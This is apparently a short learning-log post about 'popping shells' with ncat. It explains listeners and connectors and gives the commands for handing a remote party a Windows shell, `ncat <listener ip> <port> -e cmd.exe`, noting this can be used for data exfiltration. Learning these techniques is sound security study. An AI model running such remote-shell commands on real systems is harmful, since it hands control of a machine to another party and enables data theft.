## Popping Shells

This week we learned about using ncat to access a shell remotely, something that can be used for data exfil(tration).

In a ncat setup, there is always a listener, and a connector. For passing a shell, the person connecting remotely commonly is the listener, but the roles can be reversed as well.

To start a listener with ncat, run `ncat -l <port>`.
To connect to a listener, run `ncat <listener ip> <port>`. To pass a shell, append `-e cmd.exe`. This will execute the application cmd.exe, which is a shell, and let the listener interact with it remotely.